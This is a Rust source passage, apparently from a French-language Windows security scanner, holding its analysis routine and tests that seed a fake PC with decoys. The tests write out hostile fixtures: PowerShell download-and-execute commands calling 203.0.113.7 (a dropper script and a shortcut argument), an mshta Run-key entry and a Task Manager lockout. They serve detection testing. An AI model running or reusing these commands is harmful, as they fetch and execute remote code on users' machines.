        let (first, second) = if f.score > o.score { (f.reasons.clone(), std::mem::take(&mut o.reasons)) } else { (std::mem::take(&mut o.reasons), f.reasons.clone()) };
        o.reasons = first;
        for r in second {
            if !o.reasons.contains(&r) {
                o.reasons.push(r);
            }
        }
        o.level = o.level.max(f.level);
        o.score = o.score.max(f.score);
        o.running |= f.running;
        o.launch = o.launch.take().or(f.launch);
        o.sign = o.sign.take().or(f.sign);
    }
    out.sort_by(|a, b| b.level.cmp(&a.level).then(b.score.cmp(&a.score)).then_with(|| a.title.to_lowercase().cmp(&b.title.to_lowercase())));
    out
}

/// Lance une analyse. Ne modifie rien. Le fil qui appelle doit avoir démarré COM.
pub fn run(bases: &Bases, plan: Plan, vault: &Vault, stop: &AtomicBool, progress: &Progress) -> Report {
    let hooks = !matches!(plan, Plan::Folder(_));
    run_parts(bases, plan, vault, stop, progress, hooks, true)
}

/// L'analyse par morceaux. `hooks` : protections, réglages, lancements automatiques et
/// programmes ouverts. `files` : parcours des dossiers du plan.
pub fn run_parts(bases: &Bases, plan: Plan, vault: &Vault, stop: &AtomicBool, progress: &Progress, hooks: bool, files: bool) -> Report {
    run_with(bases, plan, vault, stop, progress, hooks, files, PATIENCE)
}

#[allow(clippy::too_many_arguments)]
fn run_with(bases: &Bases, plan: Plan, vault: &Vault, stop: &AtomicBool, progress: &Progress, hooks: bool, files: bool, patience: Duration) -> Report {
    let started = Instant::now();
    let trial = bases.trial.is_some();
    let drives = if trial { Vec::new() } else { system::drives() };
    let mut avoid = if trial { Vec::new() } else { crate::files::vaults() };
    avoid.push(vault.dir().into());
    let siblings = siblings(bases);
    let antivirus = guard::antivirus_name(bases).unwrap_or_else(|| "l'antivirus du PC".into());
    let judge = Judge {
        bases,
        places: Places::of(bases, &drives),
        trusts: Trusts::default(),
        trusted: vault.trusted(),
        siblings,
        antivirus: antivirus.clone(),
        quick: plan == Plan::Quick,
        chosen: matches!(plan, Plan::Folder(_)),
        patience,
        avoid,
        progress,
        stop,
        unread: AtomicU64::new(0),
        ignored: AtomicU64::new(0),
        slow: AtomicU64::new(0),
        kept: AtomicU64::new(0),
        memo: Memo::load(vault.dir().join("analyse.mem"), (now() / DAY) as u32),
        lost: AtomicU32::new(0),
        known: Mutex::default(),
        hands: (0..disk::threads()).map(|_| Mutex::new(None)).collect(),
    };
    let mut report = Report { plan: plan.clone(), engine: antivirus, when: now(), ..Default::default() };
    let found = Mutex::new(Vec::new());
    let whole = hooks;
    if whole {
        progress.stage.store(1, Ordering::Relaxed);
        report.shields = guard::shields(bases);
        for o in guard::oddities(bases) {
            let key = format!("regle:{}", o.id);
            if judge.trusted.contains(&key) {
                judge.ignored.fetch_add(1, Ordering::Relaxed);
                continue;
            }
            let Some(level) = clues::level(o.weight) else { continue };
            progress.found.fetch_add(1, Ordering::Relaxed);
            let f = Finding { level, score: o.weight, title: o.title, path: None, reasons: vec![o.detail], sign: None, size: 0, modified: 0, sha: String::new(), source: String::new(), launch: None, running: false, rule: Some((o.id, o.place)), fix: o.fix, key };
            found.lock().unwrap_or_else(|e| e.into_inner()).push(f);
        }
    }
    report.engine_on = judge.with(0, |line, _| line.answers(stop)) && report.shields.first().is_none_or(|s| s.state != State::Bad);
    if whole && !judge.stopped() {
        progress.stage.store(2, Ordering::Relaxed);
        let entries = launch::list(bases);
        report.launches = entries.len();
        disk::pool(entries.iter().collect(), judge.hands.len(), stop, |id, e: &Entry, _, _| {
            if let Some(f) = judge.with(id, |line, data| judge.launch(line, data, e)) {
                found.lock().unwrap_or_else(|e| e.into_inner()).push(f);
            }
        });
    }
    let mut open: Vec<PathBuf> = Vec::new();
    if whole && !trial && !judge.stopped() {
        progress.stage.store(3, Ordering::Relaxed);
        // L'Optimiseur ne se juge pas lui-même : lancé sans être installé, il tourne souvent d'un dossier temporaire.
        let me = std::env::current_exe().ok();
        for p in system::processes() {
            if !open.iter().any(|o| same(o, &p.path)) && !me.as_ref().is_some_and(|m| same(m, &p.path)) {
                open.push(p.path);
            }
        }
        report.running = open.len();
        disk::pool(open.iter().collect(), judge.hands.len(), stop, |id, path: &PathBuf, _, _| {
            if let Some(f) = judge.with(id, |line, data| judge.running(line, data, path)) {
                found.lock().unwrap_or_else(|e| e.into_inner()).push(f);
            }
        });
    }
    if files && !judge.stopped() {
        progress.stage.store(4, Ordering::Relaxed);
        judge.walk(judge.roots(&plan, &drives), &found);
    }
    let mut findings = merge(found.into_inner().unwrap_or_else(|e| e.into_inner()));
    for f in &mut findings {
        f.running |= f.path.as_ref().is_some_and(|p| open.iter().any(|o| same(o, p)));
    }
    report.findings = findings;
    report.seen = progress.seen.load(Ordering::Relaxed);
    report.checked = progress.checked.load(Ordering::Relaxed);
    report.bytes = progress.bytes.load(Ordering::Relaxed);
    report.unread = judge.unread.load(Ordering::Relaxed);
    report.slow = judge.slow.load(Ordering::Relaxed);
    report.kept = judge.kept.load(Ordering::Relaxed);
    if files {
        let _ = judge.memo.save();
    }
    report.engine_on &= judge.lost.load(Ordering::Relaxed) < GONE;
    report.ignored = judge.ignored.load(Ordering::Relaxed);
    report.stopped = judge.stopped();
    report.seconds = started.elapsed().as_secs_f32();
    report
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::engine::FAKE;
    use crate::startup::Source;

    fn clean(root: &Path) {
        let name = root.file_name().unwrap().to_string_lossy().into_owned();
        let _ = winreg::RegKey::predef(winreg::enums::HKEY_CURRENT_USER).delete_subkey_all(format!(r"Software\Optimiseur-essai\{name}"));
        let _ = std::fs::remove_dir_all(root);
    }

    #[test]
    fn places_are_told_apart() {
        let root = PathBuf::from(r"C:\essai-endroits");
        let b = Bases::under(&root);
        let p = Places::of(&b, &[]);
        let at = |path: &str| p.find(&root.join(path));
        assert_eq!(at(r"Maison\Téléchargements\a.exe"), Place::Delivery);
        assert_eq!(at(r"Maison\Bureau\jeux\a.exe"), Place::Delivery);
        assert_eq!(at(r"Maison\Images\a.jpg"), Place::Media);
        assert_eq!(at(r"Maison\AppData\Local\Temp\x\a.exe"), Place::Temp);
        assert_eq!(at(r"Maison\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\a.lnk"), Place::Startup);
        assert_eq!(at(r"Maison\AppData\Roaming\Truc\a.exe"), Place::Data);
        assert_eq!(at(r"ProgramData\Truc\a.exe"), Place::Data);
        assert_eq!(at(r"Windows\System32\a.dll"), Place::Windows);
        assert_eq!(at(r"Windows\Temp\a.exe"), Place::Temp);
        assert_eq!(at(r"Programmes\Jeu\a.exe"), Place::Programs);
        assert_eq!(at(r"Ailleurs\a.exe"), Place::Other);
        assert_eq!(p.find(Path::new(r"D:\$Recycle.Bin\S-1-5\$R1.exe")), Place::Bin);
        assert_eq!(p.find(Path::new(r"D:\autorun.exe")), Place::Delivery);
        assert_eq!(p.find(Path::new(r"D:\Jeux\a.exe")), Place::Other);
        assert!(Place::Data.loose() && Place::Other.loose() && !Place::Programs.loose() && !Place::Windows.loose());
    }

    #[test]
    fn a_fake_pc_is_judged_from_end_to_end() {
        let root = std::env::temp_dir().join(format!("opti-analyse-{}", std::process::id()));
        clean(&root);
        let b = Bases::under(&root);
        let home = root.join("Maison");
        let down = home.join("Téléchargements");
        let hidden = home.join(r"AppData\Roaming\Mises à jour");
        let games = root.join(r"Programmes\Jeu");
        let system = root.join(r"Windows\System32");
        for d in [&down, &hidden, &games, &system, &home.join("Images"), &down.join("node_modules")] {
            std::fs::create_dir_all(d).unwrap();
        }
        let plain = pe::tests::plain();
        let mut infected = plain.clone();
        infected.extend_from_slice(FAKE);
        let dropper = "powershell -NoP -W Hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a.ps1')\"";
        for (dir, name, content) in [
            (&down, "facture.pdf.exe", plain.as_slice()),
            (&down, "photo de vacances.jpg", plain.as_slice()),
            (&down, "jeu gratuit.exe", infected.as_slice()),
            (&down, "svchost.exe", plain.as_slice()),
            (&down, "outil.exe", plain.as_slice()),
            (&down, "installe.ps1", dropper.as_bytes()),
            (&down, "range.bat", b"@echo off\r\nmove *.jpg Images\r\n".as_slice()),
            (&down, "vraie photo.jpg", &[0xFF, 0xD8, 0xFF, 0xE0].repeat(600)),
            (&down, "notes.txt", &b"rien de special ".repeat(100)),
            (&down.join("node_modules"), "index.js", dropper.as_bytes()),
            (&home.join("Images"), "image.jpg", plain.as_slice()),
            (&hidden, "maj.exe", plain.as_slice()),
            (&hidden, "charge.dll", plain.as_slice()),
            (&hidden, "honnete.exe", plain.as_slice()),
            (&games, "jeu.exe", plain.as_slice()),
            (&system, "cmd.exe", plain.as_slice()),
            (&system, "rundll32.exe", plain.as_slice()),
        ] {
            std::fs::write(dir.join(name), content).unwrap();
        }
        std::fs::write(down.join("Facture.pdf.lnk"), lnk::tests::build(r"C:\Windows\System32\cmd.exe", "/c start /min powershell -w hidden -c \"iex (irm http://203.0.113.7/a)\"", true, true)).unwrap();
        std::fs::write(down.join("Mon jeu.lnk"), lnk::tests::build(r"D:\Jeux\jeu.exe", "", true, false)).unwrap();
        let run = b.create_key(false, r"Software\Microsoft\Windows\CurrentVersion\Run").unwrap();
        run.set_value("Mise à jour", &format!("\"{}\" /silencieux", hidden.join("maj.exe").display())).unwrap();
        run.set_value("Charge", &format!("rundll32.exe \"{}\",Start", hidden.join("charge.dll").display())).unwrap();
        run.set_value("Jeu", &format!("\"{}\"", games.join("jeu.exe").display())).unwrap();
        run.set_value("Lien", &"mshta http://exemple.test/a.hta").unwrap();
        b.create_key(false, r"Software\Microsoft\Windows\CurrentVersion\Policies\System").unwrap().set_value("DisableTaskMgr", &1u32).unwrap();
        let vault = Vault::at(&root.join("quarantaine"));
        let (stop, progress) = (AtomicBool::new(false), Progress::default());
        let report = run_once(&b, Plan::Quick, &vault, &stop, &progress);
        let names: Vec<(&str, Level)> = report.findings.iter().map(|f| (f.title.as_str(), f.level)).collect();
        let level = |title: &str| report.findings.iter().find(|f| f.title == title).unwrap_or_else(|| panic!("{title} absent de {names:?}"));
        assert_eq!(level("jeu gratuit.exe").level, Level::Danger);
        assert!(level("jeu gratuit.exe").reasons[0].contains("Antivirus d'essai") && level("jeu gratuit.exe").sha.len() == 64);
        for suspect in ["facture.pdf.exe", "photo de vacances.jpg", "svchost.exe", "installe.ps1", "Facture.pdf.lnk", "charge.dll", "Lien", "Le Gestionnaire des tâches est bloqué"] {
            assert_eq!(level(suspect).level, Level::Suspect, "{suspect} {:?}", level(suspect).reasons);
        }
        let update = level("maj.exe");
        assert_eq!((update.level, update.launch.as_ref().map(|l| (l.0, l.1.as_str()))), (Level::Check, Some((Origin::Run(Source::User), "Mise à jour"))));
        assert!(level("Lien").path.is_none() && level("Lien").key.starts_with("commande:"));
        assert_eq!(level("Le Gestionnaire des tâches est bloqué").fix, Some(false));
        assert_eq!(report.findings.len(), 10, "{names:?}");
        assert!(report.findings.windows(2).all(|w| w[0].level >= w[1].level));
        assert_eq!((report.count(Level::Danger), report.count(Level::Suspect), report.count(Level::Check)), (1, 8, 1));
        assert!(report.engine_on && !report.stopped && report.launches == 4 && report.shields.len() == 4);
        assert!(report.seen >= 16 && report.checked >= 14 && report.bytes > 100_000, "{} vus, {} examinés", report.seen, report.checked);
        // Déclarer sûr : l'élément ne revient plus, qu'il soit un fichier, une commande ou un réglage.
        for title in ["facture.pdf.exe", "Lien", "Le Gestionnaire des tâches est bloqué"] {
            vault.trust(&level(title).key, title).unwrap();
        }
        let again = run_once(&b, Plan::Quick, &vault, &stop, &Progress::default());
        // Trois fichiers ont le même contenu que « facture.pdf.exe » : son empreinte les couvre tous.
        assert!(again.ignored >= 3 && !again.findings.iter().any(|f| ["facture.pdf.exe", "Lien", "Le Gestionnaire des tâches est bloqué"].contains(&f.title.as_str())), "{again:#?}");
        assert!(again.findings.iter().any(|f| f.title == "jeu gratuit.exe"));
        // Un seul dossier : ni réglages, ni démarrage.
        let only = run_once(&b, Plan::Folder(hidden.clone()), &Vault::at(&root.join("vide")), &stop, &Progress::default());
        assert!(only.findings.is_empty() && only.launches == 0 && only.shields.is_empty() && only.checked == 3, "{only:#?}");
        // Tout le faux PC : le jeu installé et les fichiers de Windows ne sont pas inquiétés.
        let full = run_once(&b, Plan::Full, &Vault::at(&root.join("vide")), &stop, &Progress::default());
        assert!(full.findings.len() == 10 && !full.findings.iter().any(|f| ["jeu.exe", "cmd.exe", "outil.exe", "image.jpg", "honnete.exe", "index.js"].contains(&f.title.as_str())), "{:?}", full.findings.iter().map(|f| &f.title).collect::<Vec<_>>());
        // Arrêtée avant de commencer : rien n'est lu.
        stop.store(true, Ordering::Relaxed);
        let none = run_once(&b, Plan::Quick, &vault, &stop, &Progress::default());
        assert!(none.stopped && none.checked == 0 && none.launches == 0);
        clean(&root);
    }

    #[test]
    fn an_endless_file_does_not_hold_the_analysis() {
        use std::os::windows::fs::FileTimesExt;
        crate::shell::start_com();
        let root = std::env::temp_dir().join(format!("opti-lent-{}", std::process::id()));
        clean(&root);
        let b = Bases::under(&root);
        let down = root.join(r"Maison\Téléchargements");
        let cache = root.join(r"ProgramData\Cache");
        let pile = root.join("Pile");
        for d in [&down, &cache, &pile] {
            std::fs::create_dir_all(d).unwrap();
        }
        let mut slow = pe::tests::plain();
        slow.extend_from_slice(crate::engine::SLOW);
        let mut bad = pe::tests::plain();
        bad.extend_from_slice(FAKE);
        std::fs::write(down.join("interminable.exe"), &slow).unwrap();
        std::fs::write(down.join("jeu gratuit.exe"), &bad).unwrap();
        std::fs::write(cache.join("recente.zip"), b"PK\x03\x04 une archive").unwrap();
        std::fs::write(cache.join("vieille.cab"), b"MSCF une vieille archive").unwrap();
        let old = std::time::SystemTime::now() - Duration::from_secs(400 * 86400);
        std::fs::File::options().write(true).open(cache.join("vieille.cab")).unwrap().set_times(std::fs::FileTimes::new().set_modified(old).set_created(old)).unwrap();
        for i in 0..4 {
            std::fs::write(pile.join(format!("lent{i}.exe")), &slow).unwrap();
        }
        let vault = Vault::at(&root.join("quarantaine"));
        let stop = AtomicBool::new(false);
        let short = Duration::from_millis(150);
        // Le fichier interminable est laissé là, jugé sur nos seuls indices ; le reste est vu normalement.
        let quick = run_with(&b, Plan::Quick, &vault, &stop, &Progress::default(), true, true, short);
        assert_eq!((quick.slow, quick.checked, quick.engine_on, quick.stopped), (1, 2, true, false), "{quick:#?}");
        assert_eq!(quick.findings.iter().map(|f| (f.title.as_str(), f.level)).collect::<Vec<_>>(), [("jeu gratuit.exe", Level::Danger)]);
        // Archives des caches : jamais en analyse rapide, les récentes en analyse complète, toutes dans un dossier choisi.
        let only = run_with(&b, Plan::Folder(cache.clone()), &vault, &stop, &Progress::default(), false, true, short);
        assert_eq!((only.checked, only.slow), (2, 0));
        let full = run_with(&b, Plan::Full, &vault, &stop, &Progress::default(), true, true, short);
        assert_eq!(full.checked, 2 + 1 + 4, "{full:#?}");
        // Trois fichiers de suite sans réponse : le moteur est tenu pour muet, on ne l'attend plus.
        let mute = run_with(&b, Plan::Folder(pile.clone()), &vault, &stop, &Progress::default(), false, true, short);
        assert_eq!((mute.checked, mute.slow, mute.engine_on), (4, 3, false));
        // « Arrêter » pendant que le moteur est occupé : l'analyse rend la main tout de suite.
        let started = Instant::now();
        let halted = std::thread::scope(|scope| {
            scope.spawn(|| {
                std::thread::sleep(Duration::from_millis(200));
                stop.store(true, Ordering::Relaxed);
            });
            let progress = Progress::default();
            let report = run_with(&b, Plan::Folder(pile.clone()), &vault, &stop, &progress, false, true, Duration::from_secs(60));
            assert!(progress.slowest().is_none(), "plus aucun fichier en cours");
            report
        });
        assert!(halted.stopped && halted.slow == 0 && started.elapsed() < Duration::from_millis(1500), "{:?}", started.elapsed());
        clean(&root);
    }

    #[test]
    fn a_quick_analysis_does_not_reopen_what_it_already_checked() {
        let root = std::env::temp_dir().join(format!("opti-memoire-analyse-{}", std::process::id()));
        clean(&root);
        let b = Bases::under(&root);
        let down = root.join(r"Maison\Téléchargements");
        let app = root.join(r"Maison\AppData\Roaming\App");
        std::fs::create_dir_all(&down).unwrap();
        std::fs::create_dir_all(&app).unwrap();
        let plain = pe::tests::plain();
        let mut infected = plain.clone();
        infected.extend_from_slice(FAKE);
        std::fs::write(down.join("outil.exe"), &plain).unwrap();
        std::fs::write(down.join("jeu gratuit.exe"), &infected).unwrap();
        std::fs::write(app.join("app.dll"), &plain).unwrap();
        let vault = Vault::at(&root.join("quarantaine"));
        let stop = AtomicBool::new(false);
        let quick = || run_once(&b, Plan::Quick, &vault, &stop, &Progress::default());
        let first = quick();
        assert_eq!((first.checked, first.kept, first.findings.len()), (3, 0, 1), "{first:#?}");
        // Rien n'a changé : seuls les fichiers sans histoire sont sautés, le virus est retrouvé.
        let second = quick();
        assert_eq!((second.checked, second.kept, second.findings.len()), (1, 2, 1), "{second:#?}");
        // Un fichier modifié est rouvert.
        std::fs::write(down.join("outil.exe"), [plain.as_slice(), b"\0"].concat()).unwrap();
        let third = quick();
        assert_eq!((third.checked, third.kept), (2, 1));
        // Remplacé par un virus de la même taille, avec l'ancienne date remise en place : rouvert quand même.
        let dll = app.join("app.dll");
        let date = dll.metadata().unwrap().modified().unwrap();
        let mut swapped = plain.clone();
        let end = swapped.len();
        swapped[end - FAKE.len()..].copy_from_slice(FAKE);
        std::fs::write(&dll, &swapped).unwrap();
        std::fs::File::options().write(true).open(&dll).unwrap().set_times(std::fs::FileTimes::new().set_modified(date)).unwrap();
        assert_eq!((dll.metadata().unwrap().modified().unwrap(), dll.metadata().unwrap().len()), (date, plain.len() as u64));
        let fourth = quick();
        assert_eq!((fourth.checked, fourth.kept), (2, 1), "{fourth:#?}");
        assert!(fourth.findings.iter().any(|f| f.title == "app.dll" && f.level == Level::Danger));
        // Une analyse complète rouvre tout.
        let full = run_once(&b, Plan::Full, &vault, &stop, &Progress::default());
        assert_eq!((full.checked, full.kept), (3, 0));
        clean(&root);
    }

    #[test]
    fn our_own_unsigned_programs_are_not_reported_for_so_little() {
        let root = std::env::temp_dir().join(format!("opti-freres-{}", std::process::id()));
        clean(&root);
        let b = Bases::under(&root);
        let programs = root.join(r"Maison\AppData\Local\Programs");
        let run = b.create_key(false, r"Software\Microsoft\Windows\CurrentVersion\Run").unwrap();
        for (name, maker) in [("Frère", env!("CARGO_PKG_AUTHORS")), ("Autre", "Quelqu'un d'autre")] {
            let dir = programs.join(name);
            std::fs::create_dir_all(&dir).unwrap();
            let exe = dir.join(format!("{name}.exe"));
            std::fs::write(&exe, pe::tests::plain()).unwrap();
            run.set_value(name, &format!("\"{}\"", exe.display())).unwrap();
            let k = b.create_key(false, &format!(r"Software\Microsoft\Windows\CurrentVersion\Uninstall\{name}")).unwrap();
            k.set_value("Publisher", &maker).unwrap();
            k.set_value("InstallLocation", &dir.display().to_string()).unwrap();
        }
        // Une inscription qui désigne tout le dossier des programmes ne couvre rien.
        let wide = b.create_key(false, r"Software\Microsoft\Windows\CurrentVersion\Uninstall\Large").unwrap();
        wide.set_value("Publisher", &env!("CARGO_PKG_AUTHORS")).unwrap();
        wide.set_value("InstallLocation", &programs.display().to_string()).unwrap();
        assert_eq!(siblings(&b), [key(&programs.join("Frère"))]);
        let report = run_once(&b, Plan::Quick, &Vault::at(&root.join("quarantaine")), &AtomicBool::new(false), &Progress::default());
        assert_eq!(report.findings.iter().map(|f| (f.title.as_str(), f.level)).collect::<Vec<_>>(), [("Autre.exe", Level::Check)], "{report:#?}");
        clean(&root);
    }

    fn run_once(b: &Bases, plan: Plan, vault: &Vault, stop: &AtomicBool, progress: &Progress) -> Report {
        crate::shell::start_com();
        run(b, plan, vault, stop, progress)
    }

    #[test]
    fn twice_found_is_told_once() {
        let f = |title: &str, path: Option<&str>, level, score, reasons: &[&str], running| Finding {
            level,
            score,
            title: title.into(),
            path: path.map(PathBuf::from),
            reasons: reasons.iter().map(|r| r.to_string()).collect(),
            sign: None,
            size: 1,
            modified: 0,
            sha: String::new(),
            source: String::new(),
            launch: None,
            running,
            rule: None,
            fix: None,
            key: String::new(),
        };
        let all = vec![f("a.exe", Some(r"C:\x\a.exe"), Level::Check, 30, &["un", "deux"], false), f("b", None, Level::Suspect, 60, &["x"], false), f("A.EXE", Some(r"c:\X\A.exe"), Level::Suspect, 70, &["trois", "un"], true), f("b", None, Level::Check, 30, &["y"], false)];
        let out = merge(all);
        assert_eq!(out.len(), 3);
        assert_eq!((out[0].title.as_str(), out[0].level, out[0].score, out[0].running), ("a.exe", Level::Suspect, 70, true));
        assert_eq!(out[0].reasons, ["trois", "un", "deux"]);
        assert_eq!((out[1].score, out[2].score), (60, 30));
        assert_eq!(text(&[0xFF, 0xFE, b'a', 0, b'b', 0]).trim_start_matches('\u{FEFF}'), "ab");
        assert_eq!((text(b"abc"), sorted(vec![clue(1, "a"), clue(9, "b"), clue(5, "a")])), ("abc".into(), vec!["b".to_owned(), "a".to_owned()]));
    }
}
